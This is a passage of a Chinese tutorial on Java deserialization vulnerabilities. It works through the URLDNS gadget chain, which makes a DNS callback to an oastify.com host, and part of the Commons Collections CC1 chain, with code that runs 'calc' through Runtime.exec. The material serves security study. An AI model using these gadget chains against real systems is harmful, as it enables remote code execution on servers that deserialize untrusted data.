# Java 反序列化

序列化技术是开发中使用非常广泛的一项数据传输技术，用于将一台计算机中的数据传输到另一台计算机中。目前常见的反序列化技术是将数据转换为字节或者字符数据，然后直接通过网络进行传输，Web前后端开发中，前端与后端数据交互使用的JSON就是一种序列化技术

而Java序列化就是指将Java对象进行序列化的过程。JDK原生自带序列化，可以将Java对象转换为字节流或者字符流，Java生态中也有一些JSON序列化组件，如SpringBoot自带的Jackson，以及常见的FastJson、Goson等

以下是一个JDK序列化的示例

```java
import java.io.*;

public class A implements Serializable {

    public int id;
    private int age;
    public transient String name;

    public A(int id, int age, String name) {
        this.id = id;
        this.age = age;
        this.name = name;
    }

    @Override
    public String toString() {
        return "A{" +
                "id=" + id +
                ", age=" + age +
                ", name='" + name + '\'' +
                '}';
    }

    public static void main(String[] args) throws Exception {
        A a = new A(1, 20, "张三");
        serialize(a);
        A deserialize = (A) deserialize("a.ser");
        System.out.println(deserialize);
    }

    public static void serialize(Object obj) throws IOException {
        FileOutputStream fos = new FileOutputStream("a.ser");
        ObjectOutputStream oos = new ObjectOutputStream(fos);
        oos.writeObject(obj);
        oos.flush();
    }

    public static Object deserialize(String filePath) throws Exception {
        FileInputStream fis = new FileInputStream(filePath);
        ObjectInputStream ois = new ObjectInputStream(fis);
        return ois.readObject();
    }
}
```

JDK序列化要求实体类必须实现Serializable接口，Serializable接口其实并没有任何实现，而是作为一个标识符，允许JDK对其进行序列化

```java
package java.io;

public interface Serializable {
}
```

如果实体类不实现Serializable，在序列化时会抛出NotSerializableException异常

> ![](img/15.png)

对上文的a.ser进行反序列化后，可以发现name字段为null

> ![](img/16.png)

这是因为添加了transient关键字，在JDK序列化中，如果希望某个字段不进行序列化，则使用transient关键字。例如一些集合或者数组类型，类中定义了初始容量，但是实例并没有使用全部的容量，这时候就可以使用transient来减少内存占用

## writeObject & readObject

但是只添加transient关键字的话，虽然不会事先分配这个属性的内存，Java也不会自动把需要的数据进行二次序列化，开发人员必须重写writeObject和readObject方法，在对象序列化时，自动调用writeObject，同理；反序列时，自动调用readObject

```java
@Serial
private void writeObject(ObjectOutputStream stream) throws IOException {
    // 执行默认的序列化
    stream.defaultWriteObject();
    // 执行自定义序列化，为name赋值
    stream.writeUTF(name);
}

@Serial
private void readObject(ObjectInputStream stream) throws IOException, ClassNotFoundException {
    // 执行默认反序列化
    stream.defaultReadObject();
    // 为name赋值
    name = stream.readUTF();
}
```

重写writeObject和readObject后，JDK就不会执行默认的序列化和反序列化，所以先调用一次defaultWriteObject()或者defaultReadObject()，然后再进行手动序列化和反序列化。需要注意的是如果需要手动序列化多个字段，在反序列化时必须保证读取顺序与写入顺序一致

```java
@Serial
private void writeObject(ObjectOutputStream stream) throws IOException {
    // 执行默认的序列化
    stream.defaultWriteObject();
    // 执行自定义序列化，为name赋值
    stream.writeUTF(name);
    stream.writeInt(salary);
}

@Serial
private void readObject(ObjectInputStream stream) throws IOException, ClassNotFoundException {
    // 执行默认反序列化
    stream.defaultReadObject();
    // 为name赋值
    name = stream.readUTF();
    salary = stream.readInt();
}
```

> ![](img/17.png)

否则会抛出数据类型异常，这里具体异常类型根据数据类型不同而不同

```java
@Serial
private void writeObject(ObjectOutputStream stream) throws IOException {
    // 执行默认的序列化
    stream.defaultWriteObject();
    // 执行自定义序列化，为name赋值
    stream.writeUTF(name);
    stream.writeInt(salary);
}

@Serial
private void readObject(ObjectInputStream stream) throws IOException, ClassNotFoundException {
    // 执行默认反序列化
    stream.defaultReadObject();

    salary = stream.readInt();
    name = stream.readUTF();
}
```

> ![](img/18.png)

## Java反序列化漏洞

现在我们知道，如果序列化数据中重写了readObject方法，那么就会在反序列化时自动执行，那如果在readObject中编写一段危险逻辑呢？例如调用Runtime执行系统命令

```java
@Serial
private void readObject(ObjectInputStream stream) throws IOException, ClassNotFoundException {
    // 执行默认反序列化
    stream.defaultReadObject();
    // 为name赋值
    name = stream.readUTF();
    salary = stream.readInt();
    // 执行系统命令
    Runtime.getRuntime().exec("calc");
}
```

> ![](img/19.png)

所以一般的组件肯定不会主动反序列化未知的第三方类，大多依赖组件自己定义的类或者JDK提供的公共类。组件自己的类一般来说存在漏洞的概率较小，也很难利用，所以大多数攻击者会在众多的JDK类中寻找突破口

Java反序列化漏洞的核心要点是同名方法，例如类Vuln中存在一个方法test()，可以执行系统命令，但是没有被任何方法引用。另外存在一个类Test，传入一个对象，可以执行该对象的test()方法

```java
static class Vuln {
     public void test(String cmd) throws IOException {
         Runtime.getRuntime().exec(cmd);
     }
}

static class Normal {
    public static void test(Object obj) {
        obj.test();
    }
}
```

理论上来说，虽然我们不能直接调用Vuln.test()，但是可以利用Normal.test()来间接调用Vuln，如果Normal实现了Serializable，并且重写了readObject()，那么在反序列Normal时，只要我们向Normal.test()传入一个Vuln对象，就能自动调用Vuln.test()方法，完成任意命令执行

当然，像obj.test()这样的写法是完全错误的，因为这个同名方法必须是所有类都自带的方法，否则编译器会因为找不到相关方法而报错

> ![](img/20.png)

Java中所有类都自带的方法其实就是Object类的方法，因为所有类都是Object类的子类。整体来看，想要利用Java反序列化漏洞，必须满足以下几点

1. 存在一个危险方法，方法中可以完成攻击者想要的攻击逻辑
2. 危险方法被危险类的Object方法引用，或者其本身就是Object类方法
3. 危险类实现Serializable接口，并且重写Object方法

```java
static class Vuln {
     public void test(String cmd) throws IOException {
         Runtime.getRuntime().exec(cmd);
     }

     @Override
     public int hashCode() {
         try {
             test("calc");
         } catch (IOException e) {
             throw new RuntimeException(e);
         }
         return 0;
     }
}

static class Normal {
    public static void getHashCode(Object obj) {
        obj.hashCode();
    }
}
```

如上，Normal中存在一个方法getHashCode，获取对象的哈希值，而危险类Vuln中重写了hashCode方法，方法中调用了test方法，一旦向Normal.getHashCode传入一个Vuln对象，就会导致Vuln.test方法被执行

## URLDNS

Java中，Map是一个使用非常广泛的键值对集合类，HashMap是Map最常用的实现类，而HashMap其实也是一个比较好的Java反序列化漏洞入口类。HashMap为了保证键的唯一性，重写了readObject()

```java
@java.io.Serial
private void readObject(ObjectInputStream s)
    throws IOException, ClassNotFoundException {

    ObjectInputStream.GetField fields = s.readFields();

    // Read loadFactor (ignore threshold)
    float lf = fields.get("loadFactor", 0.75f);
    if (lf <= 0 || Float.isNaN(lf))
        throw new InvalidObjectException("Illegal load factor: " + lf);

    lf = Math.clamp(lf, 0.25f, 4.0f);
    HashMap.UnsafeHolder.putLoadFactor(this, lf);

    reinitialize();

    s.readInt();                // Read and ignore number of buckets
    int mappings = s.readInt(); // Read number of mappings (size)
    if (mappings < 0) {
        throw new InvalidObjectException("Illegal mappings count: " + mappings);
    } else if (mappings == 0) {
        // use defaults
    } else if (mappings > 0) {
        double dc = Math.ceil(mappings / (double)lf);
        int cap = ((dc < DEFAULT_INITIAL_CAPACITY) ?
                   DEFAULT_INITIAL_CAPACITY :
                   (dc >= MAXIMUM_CAPACITY) ?
                   MAXIMUM_CAPACITY :
                   tableSizeFor((int)dc));
        float ft = (float)cap * lf;
        threshold = ((cap < MAXIMUM_CAPACITY && ft < MAXIMUM_CAPACITY) ?
                     (int)ft : Integer.MAX_VALUE);

        // Check Map.Entry[].class since it's the nearest public type to
        // what we're actually creating.
        SharedSecrets.getJavaObjectInputStreamAccess().checkArray(s, Map.Entry[].class, cap);
        @SuppressWarnings({"rawtypes","unchecked"})
        Node<K,V>[] tab = (Node<K,V>[])new Node[cap];
        table = tab;

        // Read the keys and values, and put the mappings in the HashMap
        for (int i = 0; i < mappings; i++) {
            @SuppressWarnings("unchecked")
                K key = (K) s.readObject();
            @SuppressWarnings("unchecked")
                V value = (V) s.readObject();
            putVal(hash(key), key, value, false, false);
        }
    }
}
```

注意到最后的for循环

```java
// Read the keys and values, and put the mappings in the HashMap
for (int i = 0; i < mappings; i++) {
    @SuppressWarnings("unchecked")
        K key = (K) s.readObject();
    @SuppressWarnings("unchecked")
        V value = (V) s.readObject();
    putVal(hash(key), key, value, false, false);
}
```

这里的s.readObject()并不是调用键或者值的readObject()方法，而是从输入流中读取一个对象，然后强转为键或者值的类型。最后一行调用了putVal(hash(key), key, value, false, false)，使用HashMap自己的putVal方法来安全插入键值对

```java
static final int hash(Object key) {
    int h;
    return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16);
}
```

而在HashMap的hash()方法中，调用了key的hashCode()方法。这里就需要注意了，HashMap.hash()接收的参数类型为Object，也就是说传入任意对象，对象的hashCode()方法一定会被执行，而hashCode本身正好是一个Object方法

```java
public class A implements Serializable{

    @Override
    public int hashCode() {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
        return 0;
    }

    public static void main(String[] args) throws Exception {
        Map<A, Integer> map = new HashMap<>();
        map.put(new A(), 1);
        serialize(map);
        deserialize("a.ser");
    }

    public static void serialize(Object obj) throws IOException {
        FileOutputStream fos = new FileOutputStream("a.ser");
        ObjectOutputStream oos = new ObjectOutputStream(fos);
        oos.writeObject(obj);
        oos.flush();
    }

    public static Object deserialize(String filePath) throws Exception {
        FileInputStream fis = new FileInputStream(filePath);
        ObjectInputStream ois = new ObjectInputStream(fis);
        return ois.readObject();
    }
}
```

根据这个例子我们就可以确认，只要找到一个实现了Serializable，并且重写了hashCode()方法的类，我们就可以利用这个类，传入HashMap进行漏洞利用。JDK中的URL类正是一个可以利用的类

```java
public synchronized int hashCode() {
    if (hashCode != -1)
        return hashCode;

    hashCode = handler.hashCode(this);
    return hashCode;
}
```

在URL.hashCode()中，如果hashCode为-1，则会执行handler.hashCode()

```java
protected int hashCode(URL u) {
    int h = 0;

    // Generate the protocol part.
    String protocol = u.getProtocol();
    if (protocol != null)
        h += protocol.hashCode();

    // Generate the host part.
    InetAddress addr = getHostAddress(u);
    if (addr != null) {
        h += addr.hashCode();
    } else {
        String host = u.getHost();
        if (host != null)
            h += host.toLowerCase(Locale.ROOT).hashCode();
    }

    // Generate the file part.
    String file = u.getFile();
    if (file != null)
        h += file.hashCode();

    // Generate the port part.
    if (u.getPort() == -1)
        h += getDefaultPort();
    else
        h += u.getPort();

    // Generate the ref part.
    String ref = u.getRef();
    if (ref != null)
        h += ref.hashCode();

    return h;
}
```

其中很重要的一条

```java
// Generate the host part.
InetAddress addr = getHostAddress(u);
```

这条语句会向URL发送一条DNS解析请求，虽然无法直接进行攻击，但是可以证明其漏洞存在

```java
public static void main(String[] args) throws Exception {
    Map<URL, Integer> map = new HashMap<>();
    URL url = new URL("http://c7kzzxqf9u4pt7gb5e6agkuaq1wskj88.oastify.com");
    map.put(url, 1);
    serialize(map);
    deserialize("a.ser");
}
```

> ![](img/21.png)

BurpSuit中收到了DNS解析的请求，看起来漏洞利用成功了，但其实这里触发DNS解析的并不是deserialize，而是map.put，因为HashMap在进行put的时候，就会执行一次hash(key)

```java
public V put(K key, V value) {
    return putVal(hash(key), key, value, false, true);
}
```

回顾URL的hashCode()方法

```java
public synchronized int hashCode() {
    if (hashCode != -1)
        return hashCode;

    hashCode = handler.hashCode(this);
    return hashCode;
}
```

新对象的hashCode默认为-1，由于map.put调用了一次hashCode()，反序列化时，URL.hashCode就不再是-1，所以执行hashCode()方法时也就直接返回hashCode，不执行handler.hashCode(this)，也就无法发送DNS请求

因此，我们需要让URL的hashCode在put之前不为-1，put之后又改为-1，这就需要Java反射来实现，Java反射可以动态获取Java运行时信息，获取类和对象的信息，并加以进行修改。这里不解释什么是Java反射，如有需要详见[Java反射](https://github.com/Ki1z/Studies/blob/main/Java/JavaExpert.md)

```java
public static void main(String[] args) throws Exception {
    HashMap<URL, Integer> map = new HashMap<>();
    URL url = new URL("http://7rzujsaatpokd206p9q50fe5awgo4es3.oastify.com");
    // put之前修改hashCode为非-1
    Class<? extends URL> clazz = url.getClass();
    Field hashCode = clazz.getDeclaredField("hashCode");
    hashCode.setAccessible(true);
    hashCode.set(url, 0);
    map.put(url, 1);
    // put之后，序列化之前，设置hashCode为-1
    hashCode.set(url, -1);
    serialize(map);
    deserialize("a.ser");
}
```

> ![](img/22.png)

*注：Java9+为了保证反射安全，引入了模块系统的访问控制，JDK的模块默认不向未命名模块开放，需要添加虚拟机选项 `--add-opens java.base/java.net=ALL-UNNAMED`*

## Apache Commons Collections

Apache Commons Collections 是 Apache Commons 项目的一部分，旨在扩展 Java Collections Framework 的功能。它提供了丰富的集合类和实用工具，帮助开发者更高效地操作集合数据结构。其核心功能包括新的集合类型、高效的集合操作工具以及强大的集合装饰器

### CC1

在了解Java反序列化漏洞的基本原理后，我们来认识一下著名的CC链。CC链是指Apache Commons Collections库中存在的Java反序列化调用链，由于ACC的使用非常广泛，所以受影响的其他组件也非常多

上文我们提到，Java反序列化漏洞的根本，就是从readObject()入手，通过各种同名方法调用，最终执行Runtime.getRuntime().exec()。所以，我们也来Apache Commons Collections中进行分析，看看是否能找出一条从readObject()到最终执行Runtime.getRuntime().exec()的链条

不过我们寻找的方向是反过来的，先看看哪里能够调用exec()。不过很遗憾，没能在ACC中找到直接调用Runtime.getRuntime().exec()的点，因为这是个危险方法，一般组件不可能随便调用。那有没有可以执行任意方法的方法呢？

在org.apache.commons.collections.functors.InvokerTransformer中，有这样一个方法

```java
public Object transform(Object input) {
    if (input == null) {
        return null;
    }
    try {
        Class cls = input.getClass();
        Method method = cls.getMethod(iMethodName, iParamTypes);
        return method.invoke(input, iArgs);
            
    } catch (NoSuchMethodException ex) {
        throw new FunctorException("InvokerTransformer: The method '" + iMethodName + "' on '" + input.getClass() + "' does not exist");
    } catch (IllegalAccessException ex) {
        throw new FunctorException("InvokerTransformer: The method '" + iMethodName + "' on '" + input.getClass() + "' cannot be accessed");
    } catch (InvocationTargetException ex) {
        throw new FunctorException("InvokerTransformer: The method '" + iMethodName + "' on '" + input.getClass() + "' threw an exception", ex);
    }
}
```

接收一个参数input，获取其字节码，然后调用反射获取一个指定参数类型的方法，最后调用。这不正是反射调用的包装方法吗！来看看iMethodName和iParamTypes是否可控

```java
public InvokerTransformer(String methodName, Class[] paramTypes, Object[] args) {
    super();
    iMethodName = methodName;
    iParamTypes = paramTypes;
    iArgs = args;
}
```

在有参构造器中可以直接传入，因此可以确认这正是我们需要的最后一步，来编写相关的代码。首先确定Runtime.getRuntime().exec()的方法签名

```java
public Process exec(String command) throws IOException {
    return exec(command, null, null);
}
```

方法名为exec，参数类型为String

```java
public static void main(String[] args) throws IOException {
    InvokerTransformer transformer = new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"});
    transformer.transform(Runtime.getRuntime());
}
```

暂时的目的是打开windows计算器，所以执行calc命令，然后调用transformer的transform方法，传入Runtime的实例。Runtime在Java中是单例类，所以只能调用getRuntime()来获取Runtime的实例

但是这里不能直接这些写，因为Runtime没有实现Serializable，在序列化的时候会报错，Runtime的实例也必须通过反序列化自己来获取。我们先通过反射来尝试获取

```java
public static void main(String[] args) throws Exception {
    InvokerTransformer transformer = new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"});
    Class clazz = Runtime.class;
    Method getRuntime = clazz.getDeclaredMethod("getRuntime");
    Runtime r = (Runtime) getRuntime.invoke(null);
    transformer.transform(r);
}
```

通过反射获取Runtime的字节码，然后获取Runtime的getRuntime方法，调用方法来获取Runtime的实例。这里需要注意的是，Class类实现了Serializable接口，所以可以安全地进行序列化。同样地，这个反射获取也可以改为通过InvokerTransformer获取

```java
public static void main(String[] args) throws Exception {
    // 获取getRuntime()
    InvokerTransformer getRuntimeTransformer = new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null});
    Method getRuntime = (Method) getRuntimeTransformer.transform(Runtime.class);
    // 获取Runtime实例
    InvokerTransformer runtimeTransformer = new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null});
    Runtime runtime = (Runtime) runtimeTransformer.transform(getRuntime);
    // 调用Runtime.exec()
    InvokerTransformer execTransformer = new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"});
    execTransformer.transform(runtime);
}
```

这里稍微有些难以理解，我们仔细分析一下。在反射中，获取Runtime需要两步，第一步，获取getRuntime()方法；第二步，调用getRuntime()方法获取Runtime实例。所以在InvokerTransformer中也是相同的，需要准备两个InvokerTransformer，第一个用来获取getRuntime()方法，第二个用来调用getRuntime()方法

```java
// 获取getRuntime()
InvokerTransformer getRuntimeTransformer = new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null});
Method getRuntime = (Method) getRuntimeTransformer.transform(Runtime.class);
```

首先调用Class类的getDeclaredMethod()方法，参数为需要获取的方法名getRuntime，所以第一步的InvokerTransformer的构造器的第一个参数methodName为需要调用的方法getDeclaredMethod；第二参数paramTypes为getDeclaredMethod方法的参数类型，查阅源码可以得知

```java
@CallerSensitive
public Method getDeclaredMethod(String name, Class<?>... parameterTypes)
    throws NoSuchMethodException, SecurityException {
    checkMemberAccess(Member.DECLARED, Reflection.getCallerClass(), true);
    Method method = searchMethods(privateGetDeclaredMethods(false), name, parameterTypes);
    if (method == null) {
        throw new NoSuchMethodException(getName() + "." + name + argumentTypesToString(parameterTypes));
    }
    return method;
}
```

所以第二参数为new Class[]{String.class, Class[].class}，可变参数实际上就是一个参数数组；第三参数是调用getDeclaredMethod时传入的参数，也就是我们想要获取的方法的名称。在反射调用时我的写法为clazz.getDeclaredMethod("getRuntime")，实际上少写了第二参数null，在构造InvokerTransformer时必须写上，否则会报错IllegalArgumentException

> ![](img/23.png)

InvokerTransformer构造完成后调用transform方法，方法的参数就是Runtime.class，因为getDeclaredMethod方法位于Runtime.class中。所以，再来看第二步就比较简单了

```java
// 获取Runtime实例
InvokerTransformer runtimeTransformer = new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null});
Runtime runtime = (Runtime) runtimeTransformer.transform(getRuntime);
```

现在已经拿到了getRuntime()方法，需要调用方法的invoke()方法，构造InvokerTransformer。第一参数是需要调用的对象的方法名，也就是invoke；第二参数是invoke方法自己的参数签名，用于定位具体的方法，因为Java中支持方法重载，一个类中可以出现同名方法；第三参数是传入invoke方法的参数，在反射时我只写了一个null，构造InvokerTransformer时参数数量必须与签名保持一致，所以必须是两个null

然后调用InvokerTransformer的transform方法，传入getRuntime对象，就可以调用getRuntime()获取Runtime实例了

> ![](img/24.png)

现在已经完成了调用链的最后一步：执行exec()方法。下一步就是向上寻找，找到一个调用了transform()的方法。一般来说，调用方法应尽量避免与被调用方法重名。项目中有多个位置都调用了transform，但是可以操作的其实比较少，例如LazyMap或者TransformedMap

> ![](img/25.png)

这里我们先不选择正确的调用方法，而是模拟手动攻击链构造时，需要查阅每一条调用链的情况。我们选择BeanMap.convertType()

```java
protected Object convertType( Class newType, Object value ) 
    throws InstantiationException, IllegalAccessException, IllegalArgumentException, InvocationTargetException {
    
    // try call constructor
    Class[] types = { value.getClass() };
    try {
        Constructor constructor = newType.getConstructor( types );        
        Object[] arguments = { value };
        return constructor.newInstance( arguments );
    }
    catch ( NoSuchMethodException e ) {
        // try using the transformers
        Transformer transformer = getTypeTransformer( newType );
        if ( transformer != null ) {
            return transformer.transform( value );
        }
        return value;
    }
}
```

调用transform()的位置是第15行transformer.transform( value )，判断一个方法是否合适，就是判断其transformer和方法参数是否可控。这里的transformer来源于第13行Transformer transformer = getTypeTransformer( newType )，跟踪进入getTypeTransformer

```java
protected Transformer getTypeTransformer( Class aType ) {
    return (Transformer) defaultTransformers.get( aType );
}
```

具体逻辑是从defaultTransformers中取出一个指定类型的transformer，defaultTransformers是一个HashMap，在BeanMap创建时通过静态代码块进行赋值

```java
public static HashMap defaultTransformers = new HashMap();

static {
    defaultTransformers.put( 
        Boolean.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Boolean.valueOf( input.toString() );
            }
        }
    );
    defaultTransformers.put( 
        Character.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return new Character( input.toString().charAt( 0 ) );
            }
        }
    );
    defaultTransformers.put( 
        Byte.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Byte.valueOf( input.toString() );
            }
        }
    );
    defaultTransformers.put( 
        Short.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Short.valueOf( input.toString() );
            }
        }
    );
    defaultTransformers.put( 
        Integer.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Integer.valueOf( input.toString() );
            }
        }
    );
    defaultTransformers.put( 
        Long.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Long.valueOf( input.toString() );
            }
        }
    );
    defaultTransformers.put( 
        Float.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Float.valueOf( input.toString() );
            }
        }
    );
    defaultTransformers.put( 
        Double.TYPE, 
        new Transformer() {
            public Object transform( Object input ) {
                return Double.valueOf( input.toString() );
            }
        }
    );
}
```

defaultTransformers本身是public的，所以可以直接进利用put()进行赋值，然后再通过getTypeTransformer()返回，defaultTransformers没有泛型，不检查数据类型，所以完全可以传入一个我们自己构建的transformer。对于Key，虽然defaultTransformers没有约束，但是在getTypeTransformer()方法中要求参数类型必须是Class，所以Key也必须是Class类型

然后查找一下convertType()的调用，只有BeanMap自己的createWriteMethodArguments()调用

```java
protected Object[] createWriteMethodArguments( Method method, Object value ) throws IllegalAccessException, ClassCastException {            
    try {
        if ( value != null ) {
            Class[] types = method.getParameterTypes();
            if ( types != null && types.length > 0 ) {
                Class paramType = types[0];
                if ( ! paramType.isAssignableFrom( value.getClass() ) ) {
                    value = convertType( paramType, value );
                }
            }
        }
        Object[] answer = { value };
        return answer;
    }
    catch ( InvocationTargetException e ) {
        logInfo( e );
        throw new IllegalArgumentException( e.getMessage() );
    }
    catch ( InstantiationException e ) {
        logInfo( e );
        throw new IllegalArgumentException( e.getMessage() );
    }
}
```

我们需要控制convertType()的两个参数，第一参数paramType来源于Class paramType = types[0]，而types又来源于Class[] types = method.getParameterTypes()，getParameterTypes()是反射中Method类的一个方法，用于获取方法的参数类型，返回值是一个数组。而paramType对应getTypeTransformer()中的唯一参数，所以只需要构建或者找到一个方法，第一参数类型为我们向defaultTransformers中传入的Key的类型即可

我们先利用现有的片段尝试一下攻击链是否可用，由于createWriteMethodArguments是protected权限，所以利用反射来调用

```java
Runtime runtime = Runtime.getRuntime();
InvokerTransformer execTransformer = new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"});

BeanMap.defaultTransformers.put(int.class, execTransformer);
BeanMap beanMap = new BeanMap();
Method createWriteMethodArguments = beanMap.getClass().getDeclaredMethod("createWriteMethodArguments", Method.class, Object.class);
createWriteMethodArguments.setAccessible(true);
Method test = Test.class.getDeclaredMethod("test", int.class);
createWriteMethodArguments.invoke(beanMap, test, runtime);
```

> ![](img/26.png)

BeanMap的分析暂时到这里，其实BeanMap根本没有实现Serialize接口，根本不可能利用，不过这对于我们理解反序列化漏洞利用原理有很大帮助

回到CC1，我们重新选择正确的调用方法，CC1一般认为有两条调用链，这里我们选择TransformedMap.checkSetValue()

```java
protected Object checkSetValue(Object value) {
    return valueTransformer.transform(value);
}
```

看看有什么方法调用checkSetValue()，只有一处调用 org.apache.commons.collections.map.AbstractInputCheckedMapDecorator.MapEntry#setValue

```java
public Object setValue(Object value) {
    value = parent.checkSetValue(value);
    return entry.setValue(value);
}
```

AbstractInputCheckedMapDecorator其实是TransformedMap的父类，而TransformedMap中并没有重写MapEntry，那么是否意味着，其实TransformedMap中也能够直接调用setValue()呢？

TransformedMap的构造器权限为protected，可以通过静态方法decorate调用

```java
public static Map decorate(Map map, Transformer keyTransformer, Transformer valueTransformer) {
    return new TransformedMap(map, keyTransformer, valueTransformer);
}
```

编写一个简单调用逻辑，需要注意decorate的第三个参数valueTransformer不能为null，否则会返回一个原始map

```java
// 获取getRuntime()
InvokerTransformer getRuntimeTransformer = new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null});

Map<Object, Object> map = new HashMap<>();
map.put("key", "value");
Map transformedMap = TransformedMap.decorate(map, null, getRuntimeTransformer);
Set<Map.Entry<Object, Object>> entries = transformedMap.entrySet();
entries.forEach(e -> {
    e.setValue(1);
});
```

通过调试来看看具体执行的是哪一个setValue()

> ![](img/27.png)

可以看到，确实调用了AbstractInputCheckedMapDecorator的setValue()，并且在执行完成后抛出了FunctorException异常

> ![](img/28.png)

异常出现的根本原因是我们向Entry中插入了一个Integer类型，setValue()调用checkSetValue()，checkSetValue()又调用transform()，transform()的参数就是我们通过setValue()设置的Integer，而Integer中不存在一个名为getDeclaredMethod的方法，最终导致异常

那么如果我们传入一个Runtime.class，是否就能获取到getRuntime方法了呢？

```java
InvokerTransformer getRuntimeTransformer = new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null});
Map<Object, Object> map = new HashMap<>();
map.put("key", "value");
Map transformedMap = TransformedMap.decorate(map, null, getRuntimeTransformer);
Set<Map.Entry<Object, Object>> entries = transformedMap.entrySet();
entries.forEach(e -> {
    e.setValue(Runtime.class);
    if (e.getValue() instanceof Method)
        System.out.println("getDeclaredMethod invoked!");
});
```

> ![](img/29.png)

目前执行链已经基本建立，剩下就是寻找从readObject()到setValue()的触发链，我们查找setValue()的用法，看看有没有哪个readObject()直接调用setValue()

> ![](img/30.png)

最终发现，在sun.reflect.annotation.AnnotationInvocationHandler的readObject()中调用了setValue

```java
private void readObject(java.io.ObjectInputStream s)
    throws java.io.IOException, ClassNotFoundException {
    s.defaultReadObject();

    // Check to make sure that types have not evolved incompatibly

    AnnotationType annotationType = null;
    try {
        annotationType = AnnotationType.getInstance(type);
    } catch(IllegalArgumentException e) {
        // Class is no longer an annotation type; time to punch out
        throw new java.io.InvalidObjectException("Non-annotation type in annotation serial stream");
    }

    Map<String, Class<?>> memberTypes = annotationType.memberTypes();

    // If there are annotation members without values, that
    // situation is handled by the invoke method.
    for (Map.Entry<String, Object> memberValue : memberValues.entrySet()) {
        String name = memberValue.getKey();
        Class<?> memberType = memberTypes.get(name);
        if (memberType != null) {  // i.e. member still exists
            Object value = memberValue.getValue();
            if (!(memberType.isInstance(value) ||
                  value instanceof ExceptionProxy)) {
                memberValue.setValue(
                    new AnnotationTypeMismatchExceptionProxy(
                        value.getClass() + "[" + value + "]").setMember(
                            annotationType.members().get(name)));
            }
        }
    }
}
```

第26行调用自己属性memberValue的setValue()方法。memberValue在AnnotationInvocationHandler的有参构造器中，所以memberValue完全可控

```java
AnnotationInvocationHandler(Class<? extends Annotation> type, Map<String, Object> memberValues) {
    Class<?>[] superInterfaces = type.getInterfaces();
    if (!type.isAnnotation() ||
        superInterfaces.length != 1 ||
        superInterfaces[0] != java.lang.annotation.Annotation.class)
        throw new AnnotationFormatError("Attempt to create proxy for a non-annotation type.");
    this.type = type;
    this.memberValues = memberValues;
}
```

我们来尝试构造一个AnnotationInvocationHandler，并向构造器中传入一个TransformedMap。由于AnnotationInvocationHandler是default权限，只能通过反射来获取

```java
InvokerTransformer getRuntimeTransformer = new InvokerTransformer("getDeclaredMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null});
Map<Object, Object> map = new HashMap<>();
map.put("key", "value");
Map transformedMap = TransformedMap.decorate(map, null, getRuntimeTransformer);
Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(Class.class, Map.class);
declaredConstructor.setAccessible(true);
Object o = declaredConstructor.newInstance(Override.class, transformedMap);
```

> ![](img/31.png)

获取成功，理论上来说，对o进行反序列化就能够触发调用链了，测试一下

```java
serialize(o, "o.ser");
deserialize("o.ser");
```

> ![](img/32.png)

似乎什么都没有发生，这其实是因为在AnnotationInvocationHandler.readObject()中，调用memberValue.setValue()是有条件的，而且memberValue.setValue()默认存在一个参数

```java
if (memberType != null) {  // i.e. member still exists
    Object value = memberValue.getValue();
    if (!(memberType.isInstance(value) ||
          value instanceof ExceptionProxy)) {
        memberValue.setValue(
            new AnnotationTypeMismatchExceptionProxy(
                value.getClass() + "[" + value + "]").setMember(
                    annotationType.members().get(name)));
    }
}
```

先来试着满足两个if，第一个if为true的条件是memberType不为null，第二个if为true的条件是memberType.isInstance(value)返回false。value来自memberValue.getValue()，也就是我们传入的TransformedMap的Entry的value，进一步分析一下isInstance()方法

```java
public native boolean isInstance(Object obj);
```

这是一个jdk本地方法，由C编写，大致作用是判断obj是否是当前所在类的实例。简单来说，反序列化时，当前类为memberType，memberType的定义如下

```java
AnnotationType annotationType = null;
annotationType = AnnotationType.getInstance(type);
Map<String, Class<?>> memberTypes = annotationType.memberTypes();
Class<?> memberType = memberTypes.get(name);
```

type是构造器传入的第一个参数，参数类型是注解类；然后利用AnnotationType的getInstance()方法获取注解类的AnnotationType实例，再调用AnnotationType实例的memberTypes()获取注解类中的成员属性，并封装为一个Map，在每次遍历时，取出一个成员属性

例如我们刚才传入的Override注解，先看看定义

```java
@Target(ElementType.METHOD)
@Retention(RetentionPolicy.SOURCE)
public @interface Override {
}
```

Override中并没有任何成员属性，所以理论上来说其memberTypes为null，调试验证一下

> ![](img/33.png)

验证通过。所以如果使用Override注解，第一个if就退出了。不过Java中带有属性的注解有很多，例如元注解Target

```java
@Documented
@Retention(RetentionPolicy.RUNTIME)
@Target(ElementType.ANNOTATION_TYPE)
public @interface Target {
    /**
     * Returns an array of the kinds of elements an annotation type
     * can be applied to.
     * @return an array of the kinds of elements an annotation type
     * can be applied to
     */
    ElementType[] value();
}
```

